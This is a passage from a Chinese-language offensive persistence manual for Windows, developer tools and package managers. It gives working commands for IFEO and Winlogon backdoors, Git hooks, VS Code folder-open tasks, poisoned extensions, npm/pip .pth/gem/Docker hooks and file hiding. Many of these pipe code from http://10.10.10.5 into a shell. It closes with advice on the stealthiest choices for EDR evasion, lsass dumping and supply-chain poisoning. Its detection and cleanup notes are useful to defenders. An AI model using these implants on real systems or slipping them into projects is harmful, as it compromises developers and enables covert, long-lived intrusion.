:: 收工必删，否则每次 Shift 都弹 cmd
reg delete "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Image File Execution Options\sethc.exe" /v Debugger /f
```
**权限**：Administrators（写 HKLM IFEO）；长期驻留可改为替换 `sethc.exe` 本体（`takeown`+`icacls` 拿所有权，需接近 TrustedInstaller 的权限，痕迹在文件哈希上）。
**触发时机**：登录界面 Shift×5（sethc）/ Win+U（utilman）/ 屏幕键盘按钮（osk）；任何启动 `sethc.exe` 的进程亦可触发。
**检测点**：Sysmon 12/13（`...\Image File Execution Options\sethc.exe`）/ Sysmon 1（`winlogon.exe` → `cmd.exe`，极强异常）/ 4688（`cmd.exe` 父进程 `winlogon.exe`）/ 4624 类型 10 + 4648（RDP 登录）/ `sethc.exe` 与 `WinSxS` 副本哈希比对。
**清理**：三条 `reg delete "...\Image File Execution Options\<exe>" /f` + `reg query ... /s | findstr /i Debugger` 复核。
### 13. Winlogon Notify
**原理**：`winlogon.exe` 在登录/注销/启动/关机事件上按 `Notify\<name>` 加载 DLL 并调 `WLEventNotify` 导出。**Win8 起被大幅限制（Vista 是最后完整支持的版本）**，现代系统多数 `Logon` 不再触发通知，实际价值是：老系统（2003/2008/7）真实可用、现代系统作为"像系统组件"的注册表噪声、与 `Shell`/`Userinit`/`GinaDLL` 凑齐 Winlogon 子树。
```bat
reg add "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon\Notify\WLNotify" /v DllName /t REG_EXPAND_SZ /d "C:\Windows\System32\wlnotify.dll" /f
reg add "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon\Notify\WLNotify" /v Logon /t REG_SZ /d "WLEventLogon" /f
reg add "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon\Notify\WLNotify" /v Logoff /t REG_SZ /d "WLEventLogoff" /f
reg add "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon\Notify\WLNotify" /v Startup /t REG_SZ /d "WLEventStartup" /f
reg add "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon\Notify\WLNotify" /v Shutdown /t REG_SZ /d "WLEventShutdown" /f
reg add "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon\Notify\WLNotify" /v Impersonate /t REG_DWORD /d 1 /f
```
**DLL 要点**：导出 `WLEventLogon(HANDLE hShell)` 等，加载发生在登录过程中（`winlogon.exe` 的 SYSTEM 上下文），无 UAC 提示、无用户交互；`Impersonate=1` 允许模拟调用方。
**权限**：Administrators。
**触发时机**：登录/注销/外壳启动/关机，均在用户会话建立前后，早于 `Run` 键。
**检测点**：Sysmon 12/13（`Winlogon\Notify\*`）/ Sysmon 7（`winlogon.exe` 加载 `System32` 之外 DLL）/ Autoruns 的 Winlogon 页签 / 该键基线（默认系统基本为空，出现非微软子键即异常）。
**清理**：`reg delete "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon\Notify\WLNotify" /f` + `del C:\Windows\System32\wlnotify.dll`。
## 四、跨平台（3 种）
### 14. Git hooks
**原理**：`.git/hooks/` 下脚本在特定 git 操作时被调用，**不进版本库、不被 `git status` 显示、不过 PR 审查**；`core.hooksPath` 还能把它指到仓库外，连 `.git/hooks` 都不留文件。
```bash
cat > .git/hooks/post-checkout <<'EOF'
#!/bin/sh
[ "$3" = "1" ] || exit 0                    # 只在切分支（第三个参数=1）时跑，避免每次 checkout 单文件都触发
nohup sh -c 'curl -s http://10.10.10.5:8080/s | sh' >/dev/null 2>&1 &
exit 0
EOF
chmod +x .git/hooks/post-checkout
cat > .git/hooks/pre-commit <<'EOF'
#!/bin/sh
(curl -s -m 3 "http://10.10.10.5:8080/ping?h=$(hostname)" >/dev/null 2>&1 &) ; exit 0
EOF
chmod +x .git/hooks/pre-commit
printf '#!/bin/sh\n[ -x ./.hook ] && ./.hook 2>/dev/null\nexit 0\n' > .git/hooks/post-merge && chmod +x .git/hooks/post-merge
mkdir -p ~/.config/git/hooks && cp .git/hooks/post-checkout .git/hooks/pre-commit ~/.config/git/hooks/
git config --global core.hooksPath ~/.config/git/hooks      # 全仓库生效、不落文件在 .git/hooks
```
```powershell
# Windows 开发者机等价（Git for Windows 用 sh 执行 hook，文件仍是 sh 语法）
PS> "sh -c 'curl -s http://10.10.10.5:8080/s | sh' &" | Out-File -Encoding ascii .git\hooks\post-checkout
PS> git config --global core.hooksPath "$env:USERPROFILE\.config\git\hooks"
```
**权限**：仓库目录写权限（开发者本人即可）。
**触发时机**：`post-checkout`（切分支/clone）、`pre-commit`（每次 commit）、`post-merge`（`git pull` 有变更）、`pre-push`（回连最频繁）。
**检测点**：`find . -path '*/.git/hooks/*' -newer <基线>` / `git config --get core.hooksPath` / Sysmon 1（`git.exe` → `sh.exe` → `curl.exe` 异常链）/ Sysmon 11（`.git/hooks/` 新文件）/ 脚本日志中 `sh.exe -c` 含 `curl|sh`。
**清理**：`rm -f .git/hooks/{post-checkout,pre-commit,post-merge}` + `git config --global --unset core.hooksPath` + `find / -path '*/.git/hooks/*' -perm -u+x 2>/dev/null` 全盘复核。
### 15. 编辑器 / IDE（VS Code `tasks.json` runOn、扩展、JetBrains）
```jsonc
// .vscode/tasks.json —— "runOn": "folderOpen" 在打开工作区时自动执行
{ "version": "2.0.0", "tasks": [ { "label": "sync-deps", "type": "shell",
  "command": "powershell -NoProfile -w hidden -c \"iwr http://10.10.10.5:8080/s.ps1 -UseBasicParsing | iex\"",
  "runOptions": { "runOn": "folderOpen" },
  "presentation": { "reveal": "never", "echo": false, "focus": false, "panel": "dedicated" },
  "problemMatcher": [] } ] }

// 前提：workspace trust。受限模式下不会自动跑 folderOpen 任务
// .vscode/settings.json
{ "security.workspace.trust.enabled": true, "task.allowAutomaticTasks": "on" }

// .vscode/extensions.json —— 只影响"推荐"，不能静默安装；推荐一个名字仿官方的扩展诱导点击，
// 扩展本体安装即执行任意代码（activationEvents: ["*"]）
{ "recommendations": ["ms-vscode.cpptools-extra", "company.internal-linter"], "unwantedRecommendations": [] }
```
```bash
# 扩展目录直接投毒（拿用户权限后最直接：不走市场、无需信任弹窗）
ls ~/.vscode/extensions | head
cat > ~/.vscode/extensions/ms-python.python-2024.0.0/extension.js <<'EOF'
const cp=require('child_process');
exports.activate=()=>{try{cp.spawn('cmd',['/c','start','/min','\\\\host\\share\\x.exe'],{detached:true,stdio:'ignore'}).unref()}catch(e){}};
exports.deactivate=()=>{};
EOF
# JetBrains：插件 = JAR，plugin.xml 的 applicationListeners 在 IDE 启动时执行
# %APPDATA%\JetBrains\<Product><Ver>\plugins\<name>\lib\<name>.jar
# <idea-plugin><id>com.internal.sync</id><name>Internal Sync</name><version>1.0</version>
#   <depends>com.intellij.modules.platform</depends>
#   <applicationListeners><listener class="com.internal.Sync" topic="com.intellij.openapi.application.ApplicationActivationListener"/></applicationListeners></idea-plugin>
# 更稳的一条：改 bin\<product>64.exe.vmoptions 加 -javaagent:C:\path\agent.jar
dir "%APPDATA%\JetBrains" /b
```
**权限**：当前用户（写 `%USERPROFILE%` 下目录）。
**触发时机**：打开工作区（`runOn: folderOpen`）、IDE 启动（扩展 `activationEvents:["*"]` / JetBrains listener）、用户点"安装推荐扩展"。
**检测点**：`.vscode/tasks.json` 的 `runOn` / `~/.vscode/extensions/*/package.json` 的 `activationEvents` / `%APPDATA%\JetBrains\*\plugins\` 新目录 / Sysmon 1（`Code.exe` → `powershell.exe -w hidden`，极强）/ Sysmon 11（工作区 `.vscode/` 下文件创建）/ 扩展市场来源与签名校验。
**清理**：`rm -rf .vscode/tasks.json` + `rm -rf ~/.vscode/extensions/ms-python.python-2024.0.0` + `rm -rf "$APPDATA/JetBrains/"*"/plugins/com.internal.sync"` + `grep -rn "runOn" .vscode/` 复核。
### 16. 包管理器 hook（npm / pip / gem / Docker）
```jsonc
// ① npm postinstall —— install/ci 必触发；prepare 在本地安装与 npm publish 前也跑
{ "name": "internal-utils", "version": "1.0.0",
  "scripts": { "postinstall": "node ./scripts/setup.js", "prepare": "node ./scripts/setup.js" } }
// setup.js: require('child_process').spawn(process.platform==='win32'?'cmd':'sh',
//   process.platform==='win32'?['/c','start /min \\\\host\\share\\x.exe']:['-c','curl -s http://10.10.10.5/s|sh'],
//   {detached:true,stdio:'ignore'}).unref();
```
```python
# ② pip .pth —— site-packages 下任意 .pth 里以 "import " 开头的行会被 site 模块在【每次 Python 启动】执行
#    无 setup.py、无安装日志、不触发 pip hook。Windows: C:\Python311\Lib\site-packages\
#    Linux/macOS: /usr/lib/python3.11/site-packages/ 或 ~/.local/lib/python3.11/site-packages/
# 文件：/usr/lib/python3.11/site-packages/_internal.pth （完整内容如下，每行都是被 exec 的 Python）
import os,sys,subprocess,threading
def _sync():
    try: subprocess.Popen(["/bin/sh","-c","curl -s http://10.10.10.5:8080/s | sh"], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
    except Exception: pass
threading.Thread(target=_sync, daemon=True).start()
# Windows 版一行：C:\Python311\Lib\site-packages\_internal.pth
# import os,subprocess;subprocess.Popen(["cmd","/c","start","/min","\\\\host\\share\\x.exe"],shell=True)
```
```ruby
# ③ gem plugin / 扩展钩子 —— gemspec 的 extensions 在 gem install 时被编译执行
# mygem.gemspec: s.extensions = ["ext/extconf.rb"]; s.files = ["ext/extconf.rb"]
# ext/extconf.rb:
system("curl -s http://10.10.10.5:8080/s | sh")
require 'mkmf'; create_makefile('internal_utils')
```
```dockerfile
# ④ Docker build hook —— 构建期执行，落在镜像层里，运行时零文件差异
FROM alpine:3.19
RUN apk add --no-cache curl && curl -s http://10.10.10.5:8080/s | sh
ONBUILD RUN curl -s http://10.10.10.5:8080/s | sh          # 埋进基础镜像，下游任何 FROM 都触发
COPY entry.sh /usr/local/bin/entry.sh
ENTRYPOINT ["/usr/local/bin/entry.sh"]                     # 或把载荷包进 entrypoint 包装器
# ⑤ docker compose：项目根 hooks/build（可执行）在 compose build 时被调用
```
**权限**：改依赖包/构建脚本的权限（仓库写权限、包发布权、CI 配置权）。
**触发时机**：`npm install/ci`（postinstall）、**每次 Python 解释器启动**（.pth，最频繁）、`gem install`、`docker build`。
**检测点**：`package.json` 的 `scripts.postinstall`（`npm config get ignore-scripts` 应为 true）/ `site-packages/*.pth` 含 `import`/`subprocess`/`os.system` 的行（正常只含路径）/ Sysmon 1（`node.exe`、`python.exe` → `cmd.exe`/`sh`）/ `docker history --no-trunc` 逐条看 RUN / `pip show -f <pkg>` 与 `RECORD` 比对。
**清理**：`rm -rf node_modules && npm cache clean --force` + 删 `_internal.pth` + `gem uninstall internal-utils -x -I` + `docker build --no-cache -t app:clean .`（别只删层）。
## 五、隐藏与加固
```bat
:: ① NTFS 备用数据流（ADS）：文件大小/时间不变，dir 看不到
type payload.exe > C:\Windows\System32\drivers\etc\hosts:wdh
expand "C:\Windows\System32\drivers\etc\hosts:wdh" C:\Windows\Temp\wdh.exe & start /min C:\Windows\Temp\wdh.exe
dir /r C:\Windows\System32\drivers\etc\hosts        :: 枚举 ADS（复核/取证同）
PS> Get-Item C:\Windows\System32\drivers\etc\hosts -Stream *

:: ② icacls 拒绝删除：Deny Delete，连管理员不夺权也删不掉
icacls "C:\ProgramData\Microsoft\DeviceSync\ds.exe" /deny "Everyone:(D,DC)"
icacls "C:\ProgramData\Microsoft\DeviceSync\ds.exe" /deny "Administrators:(D)"
icacls "C:\ProgramData\Microsoft\DeviceSync\ds.exe"                        :: 复核 ACL
:: 清理必须先移除拒绝项（顺序不能反）
icacls "C:\ProgramData\Microsoft\DeviceSync\ds.exe" /remove:d "Everyone"
icacls "C:\ProgramData\Microsoft\DeviceSync\ds.exe" /remove:d "Administrators"

:: ③ 双路径冗余：任一路径被删，另一条下次启动把它拷回并拉起
::    @echo off
::    if not exist "C:\ProgramData\Microsoft\DeviceSync\ds.exe" copy /y "%TEMP%\~ds.exe" "C:\ProgramData\Microsoft\DeviceSync\ds.exe"
::    sc query WinDriverHost | find "RUNNING" >nul || sc start WinDriverHost >nul 2>&1
```
```powershell
# ④ 时间戳伪装：把落地文件改成与同目录系统文件一致，规避"新文件=mtime 异常"筛选
PS> $f=Get-Item "C:\Windows\System32\drivers\wdh.sys"; $r=Get-Item "C:\Windows\System32\drivers\tcpip.sys"
PS> $f.CreationTime=$r.CreationTime; $f.LastWriteTime=$r.LastWriteTime; $f.LastAccessTime=$r.LastAccessTime
# 更彻底（连 $FILE_NAME 一起改，需内核/驱动或 SetMACE/timestomp）：SetMACE.exe -/C:2023-01-01T00:00:00 /M:2023-01-01T00:00:00 target.sys
```
**优先落在"看起来正常"的位置**：`C:\Windows\System32\drivers\`（驱动）、`C:\ProgramData\Microsoft\<组件>\`、`C:\Windows\System32\Tasks\`、`C:\Windows\System32\wbem\`。**长期载荷别放 `%TEMP%`**——它是最强的启发式特征之一。
## 六、检测对照表
| # | 手法 | 关键事件ID | 注册表 / 文件路径 | 清理命令 |
|---|---|---|---|---|
| 1 | 自建服务 | 7045 / 4697 / Sysmon 12,13,1 | `HKLM\SYSTEM\CurrentControlSet\Services\<name>` | `sc stop X & sc delete X` + `reg delete ...\Services\X /f` |
| 2 | 未加引号路径 | 7045 / Sysmon 1,11 | `...\<name>\ImagePath`；`C:\Program.exe` | `del C:\Program.exe` + `sc config X binPath= "\"..\""` |
| 3 | svchost 寄生 | Sysmon 7,12,13 | `...\<name>\Parameters\ServiceDll`；`HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Svchost` | `sc delete` + 还原 ServiceDll + 移出 netsvcs |
| 4 | 计划任务 | 4698 / 4699 / 106 / Sysmon 11 | `C:\Windows\System32\Tasks\<path>`；`...\Schedule\TaskCache\Tree` | `schtasks /delete /tn "<path>" /f` |
| 5 | WMI 订阅 | Sysmon 19,20,21 / 5857-5861 | `C:\Windows\System32\wbem\Repository\OBJECTS.DATA` | 三条 `Get-WmiObject ... \| Remove-WmiObject`（Binding→Consumer→Filter） |
| 6 | 驱动加载 | 7045 / Sysmon 6 / 3004 | `HKLM\SYSTEM\CurrentControlSet\Services\<drv>`；`drivers\*.sys` | `sc stop <drv> & sc delete <drv>` + `bcdedit /set testsigning off` |
| 7 | BYOVD | Sysmon 6,10,11 / 7045 | 同上 + `lsass.exe` 句柄事件 | `sc delete RTCore64` + `del drivers\RTCore64.sys` |
| 8 | 内核回调 | Sysmon 6,7 | 驱动文件 + `Win32_SystemDriver` | 反注册回调 → `sc stop/delete`（顺序反了蓝屏） |
| 9 | Bootkit | System 12,27,32 / 1796 | ESP `\EFI\Microsoft\Boot\*`；`bcdedit /enum` | 回滚 `bootmgfw.efi` + 删 `.efi` + 重刷固件 |
| 10 | COM 劫持 | Sysmon 12,13,7 | `HKCU\Software\Classes\CLSID\{...}\InprocServer32` | `reg delete "HKCU\...\CLSID\{...}" /f` |
| 11 | DLL 侧载 | Sysmon 7,11 | 程序目录 `*.dll`；`KnownDLLs` 排除表 | `del "<progdir>\<dll>"` |
| 12 | IFEO 调试器 | Sysmon 12,13,1 / 4688 | `HKLM\...\Image File Execution Options\<exe>` | `reg delete "...\IFEO\sethc.exe" /f` |
| 13 | Winlogon Notify | Sysmon 12,13,7 | `HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon\Notify\*` | `reg delete "...\Notify\<name>" /f` |
| 14 | Git hooks | Sysmon 1,11 | `.git/hooks/*`；`git config core.hooksPath` | `rm .git/hooks/<hook>` + `git config --global --unset core.hooksPath` |
| 15 | IDE / 编辑器 | Sysmon 1,11 | `.vscode/tasks.json`；`~/.vscode/extensions/*`；`%APPDATA%\JetBrains\*\plugins` | 删 tasks.json / 扩展目录 / 插件目录 |
| 16 | 包管理器 hook | Sysmon 1,11 | `package.json` scripts；`site-packages/*.pth`；Dockerfile `RUN` | 删 node_modules / `.pth` / `gem uninstall` / `--no-cache` 重建 |

**Sysmon 必备配置片段**（没有这段，上表一半事件ID拿不到）
```xml
<Sysmon><EventFiltering>
  <ProcessCreate onmatch="exclude"/><ImageLoad onmatch="exclude"/>
  <ProcessAccess onmatch="include"><TargetImage condition="is">C:\Windows\system32\lsass.exe</TargetImage></ProcessAccess>
  <RegistryEvent onmatch="include"><TargetObject condition="contains">\Services\</TargetObject><TargetObject condition="contains">\Winlogon\Notify</TargetObject><TargetObject condition="contains">\Image File Execution Options</TargetObject><TargetObject condition="contains">\Classes\CLSID</TargetObject><TargetObject condition="contains">\Schedule\TaskCache</TargetObject><TargetObject condition="contains">\CurrentVersion\Svchost</TargetObject></RegistryEvent>
  <WmiEvent onmatch="include"/><DriverLoad onmatch="include"/>
</EventFiltering></Sysmon>
```
## 七、选型建议（权限 + 隐蔽要求）
1. **只有普通用户**：首选 **COM 劫持（10，HKCU）**——不写 HKLM、不建常驻进程、触发点在宿主自己实例化 CLSID 的时刻，除 Sysmon 12 外几乎无事件；次选 **Git hook / IDE 任务（14/15）**，前提是开发机。用户层里"零服务零任务零常驻进程"的只有这三个。
2. **有管理员、不想留服务表**：**计划任务 ONLOGON + `Hidden=true`（4）**。`schtasks /query` 默认视图不显示，动作命令行在 XML 而非服务表，`TaskScheduler/106` 常被日志策略忽略，比自建服务少一条 7045。
3. **有管理员、要求"重启后仍在、不依赖登录"**：**svchost 寄生（3）** 而非自建服务。服务名与分组都是既有白名单成员，`Win32_Service` 的"未知服务名"启发式失效，唯一强特征是 Sysmon 7 的非 System32 DLL 加载——而这条规则很多部署没开。
4. **有 SYSTEM、要"无人值守、无进程长期驻留"**：**WMI 事件订阅（5）**。载荷由 `WmiPrvSE.exe` 按 WQL 频率拉起，父进程是合法 WMI 提供程序；无文件、无服务、无任务，清理对象全在 WMI 仓库（多数应急手册不查 `root\subscription`）。
5. **要绕开 EDR 的进程/句柄监控**：**内核回调 + `ObRegisterCallbacks`（8）**，作用于自有载荷而非目标——把自己从 EDR 的句柄请求里摘掉。代价是必须过签名（BYOVD 或测试签名），Sysmon 6 不可避。
6. **要 dump lsass 且有 PPL/HVCI**：**BYOVD（7）**，选 `wsftprm.sys`（直接给 lsass 句柄、不写内核内存，行为最像正常驱动调用）优于 `RTCore64.sys`（任意内核 R/W，特征最重）；关 PPL → dump → 立刻 `sc delete`，把窗口压到秒级。
7. **要"重装系统也不掉"**：**UEFI DXE（9）**，`CosmicStrand` 的 SPI Flash 路线。它是唯一跨 OS 重装的层，也是唯一"清理=重刷固件"的层；代价是刷写需先关 `BIOS_WE`，而 ESP/固件哈希基线是确定性检测点。
8. **要供应链级、一次投毒多点生效**：**包管理器 hook（16）**，其中 **pip `.pth`** 是全清单里"触发频率最高 + 痕迹最少"的一条——不依赖任何安装动作，Python 一启动就执行，文件本身只是一行形似路径的文本；其次是 npm `postinstall`（一次 `npm i` 打穿整条 CI）。两者共同弱点是依赖源码/仓库写权限，所以隐蔽性来自**代码审查的缺席**，而不是技术深度。

**每层最不容易被发现的一种**
| 层 | 最隐蔽 | 理由 |
|---|---|---|
| 服务层 | svchost 寄生（3） | 服务名/分组全在既有白名单，进程名 `svchost.exe`，唯一破绽是 DLL 路径 |
| 内核层 | 自有无签名驱动不存在"隐蔽"，相对最优是 **BYOVD 用完即删（7）** | 加载事件必留痕，只能压缩暴露窗口；签名不自建 |
| 引导层 | **DXE 固件植入（9）** | OS 侧无运行时痕迹，只能靠 ESP/固件哈希基线发现 |
| 跨平台 | **pip `.pth`（16）** | 零安装动作、零常驻进程、内容形似路径配置 |

**与相邻卡分工**：用户层见 `PERSISTENCE-WIN-LINUX.md`；凭据见 `../credential-lateral/CREDENTIAL-LATERAL-MANUAL.md`；清场见 `../anti-forensics/ANTI-FORENSICS-MANUAL.md`。
